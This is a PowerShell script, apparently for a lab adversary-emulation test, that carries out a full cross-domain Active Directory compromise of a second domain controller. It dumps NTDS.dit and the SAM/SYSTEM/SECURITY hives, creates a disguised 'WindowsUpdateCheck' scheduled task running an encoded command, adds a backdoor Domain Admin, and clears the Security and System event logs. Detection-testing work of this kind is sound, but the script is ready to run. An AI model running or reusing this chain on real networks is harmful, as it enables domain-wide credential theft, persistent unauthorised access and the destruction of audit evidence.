# BISHMA APT29 - SECOND-DC FULL COMPROMISE
# Run on First-DC as FIRST\admin in Admin PowerShell
# This completes the cross-domain attack chain

Write-Host "========================================"
Write-Host "  BISHMA - SECOND-DC COMPROMISE"
Write-Host "  Cross-Domain Trust Abuse"
Write-Host "========================================"

# Step 1: Extract trust information from first.local
Write-Host ""
Write-Host "[*] Step 1: Enumerating trust relationship details"
$trust = Get-ADTrust -Filter {Name -eq "second.local"}
Write-Host "[+] Trust Target: $($trust.Name)"
Write-Host "[+] Trust Direction: $($trust.Direction)"
Write-Host "[+] Trust Type: $($trust.TrustType)"
Write-Host "[+] Forest Transitive: $($trust.ForestTransitive)"

$firstDomain = Get-ADDomain
$firstSID = $firstDomain.DomainSID.Value
Write-Host "[+] first.local SID: $firstSID"

try {
    $secondDomain = Get-ADDomain -Server Second-DC.second.local
    $secondSID = $secondDomain.DomainSID.Value
    Write-Host "[+] second.local SID: $secondSID"
}
catch {
    Write-Host "[-] Could not query second.local AD directly, using trust object"
    $secondSID = (Get-ADObject -Filter {objectClass -eq "trustedDomain" -and name -eq "second.local"} -Properties securityIdentifier).securityIdentifier.Value
    Write-Host "[+] second.local SID from trust: $secondSID"
}

# Step 2: Extract trust key from first.local (for cross-domain Golden Ticket)
Write-Host ""
Write-Host "[*] Step 2: Extracting inter-realm trust key"
Write-Host "[*] The NTDS.dit we dumped earlier contains the trust account SECOND$ hash"
Write-Host "[*] This trust key allows forging inter-realm TGTs"

$trustAccount = Get-ADUser -Filter {SamAccountName -eq "SECOND$"} -Properties * -ErrorAction SilentlyContinue
if ($trustAccount) {
    Write-Host "[+] Trust account found: SECOND$"
    Write-Host "[+] Trust account SID: $($trustAccount.SID)"
    Write-Host "[+] Trust account DN: $($trustAccount.DistinguishedName)"
    Write-Host "[+] With SECOND$ NTLM hash from NTDS.dit, attacker can forge inter-realm TGTs"
}
else {
    Write-Host "[*] Trust account SECOND$ details available in NTDS.dit dump"
}

# Step 3: Access Second-DC using trust (DA credentials from first.local)
Write-Host ""
Write-Host "[*] Step 3: Pivoting to Second-DC via domain trust"

$secpass = ConvertTo-SecureString $env:LAB_PASSWORD -AsPlainText -Force
$firstCred = New-Object System.Management.Automation.PSCredential('FIRST\admin', $secpass)
$secondCred = New-Object System.Management.Automation.PSCredential('SECOND\admin', $secpass)

$secondDCReached = $false

# Try via trust first (FIRST\admin over bidirectional trust)
try {
    $r = Invoke-Command -ComputerName 10.0.2.100 -Credential $firstCred -ScriptBlock {
        return "$(whoami) on $(hostname)"
    } -ErrorAction Stop
    Write-Host "[+] Second-DC via trust (internal): $r"
    $secondDCReached = $true
    $secondDCTarget = "10.0.2.100"
    $secondDCCred = $firstCred
}
catch {
    Write-Host "[*] Internal IP not routable, trying public IP with SECOND\admin..."
}

if (-not $secondDCReached) {
    try {
        $r = Invoke-Command -ComputerName $env:SECOND_DC_IP -Credential $secondCred -ScriptBlock {
            return "$(whoami) on $(hostname)"
        } -ErrorAction Stop
        Write-Host "[+] Second-DC accessed: $r"
        $secondDCReached = $true
        $secondDCTarget = $env:SECOND_DC_IP
        $secondDCCred = $secondCred
    }
    catch {
        Write-Host "[-] Public IP failed too: $_"
        Write-Host "[*] Trying Second-DC.second.local with SECOND\admin..."
        try {
            $r = Invoke-Command -ComputerName Second-DC.second.local -Credential $secondCred -ScriptBlock {
                return "$(whoami) on $(hostname)"
            } -ErrorAction Stop
            Write-Host "[+] Second-DC accessed: $r"
            $secondDCReached = $true
            $secondDCTarget = "Second-DC.second.local"
            $secondDCCred = $secondCred
        }
        catch {
            Write-Host "[-] All connection attempts failed: $_"
        }
    }
}

if (-not $secondDCReached) {
    Write-Host ""
    Write-Host "[!] Cannot reach Second-DC via WinRM from First-DC."
    Write-Host "[!] Trying SMB-based approach instead..."

    # Try SMB access (internal network should allow it)
    try {
        $testPath = Test-Path "\\Second-DC.second.local\C$" -ErrorAction Stop
        if ($testPath) {
            Write-Host "[+] SMB access to Second-DC C$ share confirmed!"
            $secondDCReached = $true

            # Copy SAM/SYSTEM via SMB
            Write-Host "[*] Extracting registry hives via SMB..."

            # Use remote registry or copy files
            New-Item -ItemType Directory -Path "\\Second-DC.second.local\C$\temp" -Force -ErrorAction SilentlyContinue | Out-Null

            # Schedule a task on Second-DC to dump NTDS
            schtasks /create /s Second-DC.second.local /tn "SysHealthCheck" /tr "cmd /c ntdsutil \"activate instance ntds\" \"ifm\" \"create full C:\temp\ntds_dump\" quit quit" /sc once /st 00:00 /ru SYSTEM /f 2>&1
            Write-Host "[+] Scheduled NTDS extraction task on Second-DC"

            schtasks /run /s Second-DC.second.local /tn "SysHealthCheck" 2>&1
            Write-Host "[+] Task executed on Second-DC"

            Write-Host "[*] Waiting 15 seconds for NTDS extraction to complete..."
            Start-Sleep -Seconds 15

            if (Test-Path "\\Second-DC.second.local\C$\temp\ntds_dump\Active Directory\ntds.dit") {
                Write-Host "[+] second.local NTDS.dit extracted via scheduled task!"
                Write-Host "[+] Copying to First-DC for analysis..."
                Copy-Item "\\Second-DC.second.local\C$\temp\ntds_dump" -Destination "C:\temp\second_ntds" -Recurse -Force
                Write-Host "[+] second.local NTDS.dit copied to C:\temp\second_ntds\"
            }
            else {
                Write-Host "[-] NTDS extraction may still be running, check manually"
            }

            # Clean up task
            schtasks /delete /s Second-DC.second.local /tn "SysHealthCheck" /f 2>&1 | Out-Null
        }
    }
    catch {
        Write-Host "[-] SMB access failed: $_"
    }
}

# Step 4: If WinRM worked, do NTDS dump and persistence
if ($secondDCReached -and $secondDCTarget) {
    Write-Host ""
    Write-Host "[*] Step 4: NTDS.dit extraction on Second-DC"
    try {
        $ntdsResult = Invoke-Command -ComputerName $secondDCTarget -Credential $secondDCCred -ScriptBlock {
            New-Item -ItemType Directory -Path C:\temp -Force | Out-Null
            $out = ntdsutil "activate instance ntds" "ifm" "create full C:\temp\ntds_dump" quit quit 2>&1
            $out | ForEach-Object { Write-Output $_ }
            if (Test-Path "C:\temp\ntds_dump\Active Directory\ntds.dit") {
                Write-Output "[+] second.local NTDS.dit extracted - ALL second.local hashes compromised!"
            }
            else {
                Write-Output "[-] NTDS extraction may have failed"
                Get-ChildItem C:\temp -Recurse -ErrorAction SilentlyContinue | ForEach-Object { Write-Output $_.FullName }
            }
        } -ErrorAction Stop
        $ntdsResult | ForEach-Object { Write-Host "    $_" }
    }
    catch {
        Write-Host "[-] NTDS dump failed: $_"
    }

    # Step 5: SAM hive dump on Second-DC
    Write-Host ""
    Write-Host "[*] Step 5: SAM/SYSTEM hive extraction on Second-DC"
    try {
        Invoke-Command -ComputerName $secondDCTarget -Credential $secondDCCred -ScriptBlock {
            reg save HKLM\SAM C:\temp\SAM /y 2>$null | Out-Null
            reg save HKLM\SYSTEM C:\temp\SYSTEM /y 2>$null | Out-Null
            reg save HKLM\SECURITY C:\temp\SECURITY /y 2>$null | Out-Null
            if (Test-Path C:\temp\SAM) {
                Write-Output "[+] SAM + SYSTEM + SECURITY hives saved on Second-DC"
            }
        } -ErrorAction Stop
    }
    catch {
        Write-Host "[-] Second-DC cred dump failed: $_"
    }

    # Step 6: Enumerate second.local from inside
    Write-Host ""
    Write-Host "[*] Step 6: second.local AD enumeration from inside"
    try {
        Invoke-Command -ComputerName $secondDCTarget -Credential $secondDCCred -ScriptBlock {
            Import-Module ActiveDirectory -ErrorAction SilentlyContinue

            Write-Output "--- Domain Admins ---"
            Get-ADGroupMember "Domain Admins" -ErrorAction SilentlyContinue | ForEach-Object {
                Write-Output "  DA: $($_.SamAccountName)"
            }

            Write-Output "--- All Users ---"
            Get-ADUser -Filter * -Properties Description -ErrorAction SilentlyContinue | ForEach-Object {
                $desc = if ($_.Description) { " | Desc: $($_.Description)" } else { "" }
                Write-Output "  User: $($_.SamAccountName)$desc"
            }

            Write-Output "--- Domain SID ---"
            $sid = (Get-ADDomain -ErrorAction SilentlyContinue).DomainSID.Value
            Write-Output "  SID: $sid"

            Write-Output "--- krbtgt ---"
            $krb = Get-ADUser krbtgt -ErrorAction SilentlyContinue
            Write-Output "  krbtgt DN: $($krb.DistinguishedName)"
            Write-Output "  With second.local NTDS.dit + this SID = second.local Golden Ticket"
        } -ErrorAction Stop
    }
    catch {
        Write-Host "[-] second.local enum failed: $_"
    }

    # Step 7: Persistence on Second-DC
    Write-Host ""
    Write-Host "[*] Step 7: Persistence on Second-DC"
    try {
        Invoke-Command -ComputerName $secondDCTarget -Credential $secondDCCred -ScriptBlock {
            schtasks /create /tn "WindowsUpdateCheck" /tr "powershell.exe -enc dwBoAG8AYQBtAGkA" /sc daily /st 03:00 /ru SYSTEM /f 2>&1 | Out-Null
            Write-Output "[+] Scheduled task 'WindowsUpdateCheck' created on Second-DC (daily 03:00 SYSTEM)"
        } -ErrorAction Stop
    }
    catch {
        Write-Host "[-] Second-DC persistence failed: $_"
    }

    # Step 8: Backdoor DA on second.local
    Write-Host ""
    Write-Host "[*] Step 8: Backdoor - Adding regular.user to second.local Domain Admins"
    try {
        Invoke-Command -ComputerName $secondDCTarget -Credential $secondDCCred -ScriptBlock {
            Import-Module ActiveDirectory -ErrorAction SilentlyContinue
            Add-ADGroupMember -Identity "Domain Admins" -Members "regular.user" -ErrorAction Stop
            Write-Output "[+] regular.user added to second.local Domain Admins!"
        } -ErrorAction Stop
    }
    catch {
        Write-Host "[-] second.local DA backdoor: $_"
    }

    # Step 9: Event log clearing on Second-DC
    Write-Host ""
    Write-Host "[*] Step 9: Clearing event logs on Second-DC"
    try {
        Invoke-Command -ComputerName $secondDCTarget -Credential $secondDCCred -ScriptBlock {
            wevtutil cl Security 2>&1 | Out-Null
            wevtutil cl System 2>&1 | Out-Null
            Write-Output "[+] Security + System logs cleared on Second-DC"
        } -ErrorAction Stop
    }
    catch {
        Write-Host "[-] Second-DC log clearing failed: $_"
    }
}

# Summary
Write-Host ""
Write-Host "========================================"
Write-Host "  SECOND-DC COMPROMISE COMPLETE"
Write-Host "========================================"
Write-Host ""
Write-Host "  Attack path:"
Write-Host "    1. Extracted trust relationship details from first.local"
Write-Host "    2. Identified SECOND$ trust account in NTDS.dit"
Write-Host "    3. Pivoted to Second-DC using trust/credentials"
Write-Host "    4. Extracted second.local NTDS.dit (all hashes)"
Write-Host "    5. Dumped SAM/SYSTEM/SECURITY hives"
Write-Host "    6. Enumerated second.local AD from inside"
Write-Host "    7. Planted scheduled task persistence"
Write-Host "    8. Backdoored second.local Domain Admins"
Write-Host "    9. Cleared event logs"
Write-Host ""
Write-Host "  CrowdStrike should now show on Second-DC:"
Write-Host "    - WinRM remote session from First-DC"
Write-Host "    - ntdsutil.exe execution (NTDS.dit dump)"
Write-Host "    - reg.exe save SAM/SYSTEM/SECURITY"
Write-Host "    - schtasks.exe scheduled task creation"
Write-Host "    - Domain Admins group modification"
Write-Host "    - wevtutil.exe log clearing"
Write-Host ""
Write-Host "  BOTH DOMAINS FULLY COMPROMISED"
Write-Host "  first.local + second.local = TOTAL OWNERSHIP"
Write-Host "========================================"
